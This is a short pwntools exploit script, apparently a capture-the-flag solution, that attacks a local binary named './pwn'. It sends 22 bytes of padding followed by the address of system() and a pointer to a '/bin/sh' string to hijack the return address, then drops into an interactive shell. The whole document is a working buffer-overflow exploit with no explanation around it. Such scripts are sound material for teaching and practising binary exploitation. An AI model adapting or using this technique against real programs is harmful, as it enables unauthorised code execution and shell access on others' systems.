from pwn import *
p =process('./pwn')
offset = 22
binsh = 0x8048750
system = 0x080483A0
payload = b'a' * 22 + p32(system) + p32(0) + p32(binsh)
p.sendline(payload)
p.interactive()
